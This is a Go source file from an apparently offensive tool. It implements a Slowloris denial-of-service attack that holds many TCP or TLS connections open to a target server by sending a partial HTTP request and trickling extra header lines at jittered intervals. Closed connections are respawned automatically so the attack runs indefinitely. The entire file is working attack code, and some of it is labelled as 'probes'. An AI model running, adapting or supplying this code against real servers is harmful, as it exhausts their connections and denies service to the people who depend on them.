package slowloris

import (
	"bufio"
	"context"
	"crypto/tls"
	"fmt"
	"math"
	"math/rand"
	"net"
	"os"
	"os/signal"
	"sync"
	"sync/atomic"
	"syscall"
	"time"

	"github.com/qxbao/orcat/utils"
	"github.com/qxbao/orcat/utils/models"
	"go.uber.org/zap"
)

type SlowlorisAttack struct {
	models.Attack
	logger *zap.Logger
}

func New(config *utils.Config) *SlowlorisAttack {
	opt := zap.NewDevelopmentConfig()
	opt.DisableCaller = true
	logger, _ := opt.Build()

	return &SlowlorisAttack{
		Attack: models.Attack{
			Name:    "Slowloris",
			Version: "1.0",
			Config:  *config,
		},
		logger: logger,
	}
}

var _ models.AttackInterface = (*SlowlorisAttack)(nil)

type probeState string

const (
	statePending probeState = "PENDING"
	stateActive  probeState = "ACTIVE"
	stateClosed  probeState = "CLOSED"
	stateTimeout probeState = "TIMEOUT"
	stateError   probeState = "ERROR"
)

type probeResult struct {
	id        int
	state     probeState
	duration  time.Duration
	chunks    int
	err       string
	startTime time.Time
}

func calculateInterval(baseInterval time.Duration, chunkCount int) time.Duration {
	growthFactor := 1.0 + 0.1*math.Sqrt(float64(chunkCount))
	if growthFactor > 2.0 {
		growthFactor = 2.0
	}

	adjustedInterval := time.Duration(float64(baseInterval) * growthFactor)
	jitterPercent := 0.3
	jitterRange := float64(adjustedInterval) * jitterPercent
	jitter := (rand.Float64()*2 - 1) * jitterRange

	finalInterval := time.Duration(float64(adjustedInterval) + jitter)

	minInterval := baseInterval / 2
	if finalInterval < minInterval {
		finalInterval = minInterval
	}

	return finalInterval
}

func (s *SlowlorisAttack) Start() error {
	addr := s.Config.GetAddr()
	nThread := *s.Config.Nthread

	s.logger.Info("Starting Slowloris infinite attack with auto-respawn",
		zap.String("addr", addr),
		zap.Int("threads", nThread),
		zap.Duration("interval", *s.Config.Interval),
		zap.Duration("max_duration", *s.Config.MaxDuration),
		zap.Bool("tls", *s.Config.UseTLS),
		zap.Bool("skip_tls_verify", *s.Config.SkipTLS),
		zap.String("sni", *s.Config.SNI),
	)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, os.Interrupt, syscall.SIGTERM)

	results := make([]probeResult, nThread)
	var mu sync.Mutex
	respawnChan := make(chan int, nThread*10)

	go func() {
		tick := time.NewTicker(1 * time.Second)
		defer tick.Stop()
		for {
			select {
			case <-ctx.Done():
				return
			case <-tick.C:
				mu.Lock()
				for i := range results {
					if results[i].state == stateActive && !results[i].startTime.IsZero() {
						results[i].duration = time.Since(results[i].startTime)
					}
				}
				mu.Unlock()
			}
		}
	}()

	for i := 0; i < nThread; i++ {
		results[i] = probeResult{
			id:    i + 1,
			state: statePending,
		}
	}

	go func() {
		for {
			select {
			case <-ctx.Done():
				return
			case idx := <-respawnChan:
				time.Sleep(500 * time.Millisecond)
				go s.runProbeWithRespawn(ctx, idx+1, &results[idx], &mu, respawnChan, idx)
			}
		}
	}()

	for i, result := range results {
		go s.runProbeWithRespawn(ctx, i+1, &result, &mu, respawnChan, i)
	}

	ticker := time.NewTicker(300 * time.Millisecond)
	defer ticker.Stop()
	printer := &utils.Printer{}

	for {
		select {
		case <-sigChan:
			fmt.Println()
			s.logger.Info("Received interrupt signal, shutting down gracefully...")
			cancel()
			time.Sleep(500 * time.Millisecond)
			mu.Lock()
			printTable(results, printer)
			mu.Unlock()
			fmt.Println()
			s.logger.Info("Shutdown complete")
			return nil
		case <-ticker.C:
			mu.Lock()
			printTable(results, printer)
			mu.Unlock()
		}
	}
}

func (s *SlowlorisAttack) runProbeWithRespawn(ctx context.Context, id int, res *probeResult, mu *sync.Mutex, respawnChan chan int, idx int) {
	s.runProbe(ctx, id, res, mu)
	select {
	case <-ctx.Done():
		return
	default:
		mu.Lock()
		finalState := res.state
		mu.Unlock()

		if finalState == stateError || finalState == stateClosed {
			select {
			case respawnChan <- idx:
			case <-ctx.Done():
				return
			}
		}
		if finalState == stateTimeout {
			select {
			case respawnChan <- idx:
			case <-ctx.Done():
				return
			}
		}
	}
}

func (s *SlowlorisAttack) runProbe(ctx context.Context, id int, res *probeResult, mu *sync.Mutex) {
	start := time.Now()
	mu.Lock()
	res.id = id
	res.state = statePending
	res.chunks = 0
	res.duration = 0
	res.err = ""
	mu.Unlock()

	dialer := &net.Dialer{
		Timeout: *s.Config.DialTimeout,
	}
	var conn net.Conn
	var err error

	if *s.Config.UseTLS {
		tlsConf := &tls.Config{
			ServerName:         *s.Config.SNI,
			InsecureSkipVerify: *s.Config.SkipTLS,
		}
		d := &tls.Dialer{NetDialer: dialer, Config: tlsConf}
		conn, err = d.DialContext(ctx, "tcp", s.Config.GetAddr())
	} else {
		conn, err = dialer.DialContext(ctx, "tcp", s.Config.GetAddr())
	}

	if err != nil {
		mu.Lock()
		res.state = stateError
		res.err = fmt.Sprintf("dial: %v", err)
		res.duration = time.Since(start)
		mu.Unlock()
		return
	}
	defer conn.Close()

	mu.Lock()
	res.state = stateActive
	res.startTime = start
	mu.Unlock()
	header := fmt.Sprintf("GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: probe\r\n", *s.Config.OriginHost)
	if _, err := conn.Write([]byte(header)); err != nil {
		mu.Lock()
		res.state = stateError
		res.err = fmt.Sprintf("write: %v", err)
		res.duration = time.Since(start)
		mu.Unlock()
		return
	}

	reader := bufio.NewReader(conn)
	var closed int32
	go func() {
		for {
			_ = conn.SetReadDeadline(time.Now().Add(2 * time.Second))
			_, err := reader.Peek(1)
			if err != nil {
				if ne, ok := err.(net.Error); ok && ne.Timeout() {
					select {
					case <-ctx.Done():
						return
					default:
						continue
					}
				}
				atomic.StoreInt32(&closed, 1)
				return
			}
			atomic.StoreInt32(&closed, 1)
			return
		}
	}()

	for {
		mu.Lock()
		currentChunks := res.chunks
		mu.Unlock()
		interval := calculateInterval(*s.Config.Interval, currentChunks)

		select {
		case <-ctx.Done():
			mu.Lock()
			res.state = stateTimeout
			res.duration = time.Since(start)
			mu.Unlock()
			return
		case <-time.After(interval):
			if atomic.LoadInt32(&closed) == 1 {
				mu.Lock()
				res.state = stateClosed
				res.duration = time.Since(start)
				mu.Unlock()
				return
			}
			mu.Lock()
			line := fmt.Sprintf("X-Probe-%d: %d\r\n", id, res.chunks)
			mu.Unlock()
			if _, err := conn.Write([]byte(line)); err != nil {
				mu.Lock()
				res.state = stateError
				res.err = err.Error()
				res.duration = time.Since(start)
				mu.Unlock()
				return
			}
			mu.Lock()
			res.chunks++
			mu.Unlock()
			if time.Since(start) > *s.Config.MaxDuration {
				mu.Lock()
				res.state = stateTimeout
				res.duration = time.Since(start)
				mu.Unlock()
				return
			}
		}
	}
}

func printTable(results []probeResult, printer *utils.Printer) {
	printer.PrintTable(
		[]string{"Thread ID", "State", "Duration", "Chunks Sent", "Error"},
		func() [][]string {
			rows := make([][]string, len(results))
			for i, r := range results {
				rows[i] = []string{
					fmt.Sprintf("%d", r.id),
					string(r.state),
					r.duration.String(),
					fmt.Sprintf("%d", r.chunks),
					r.err,
				}
			}
			return rows
		}(),
	)
}
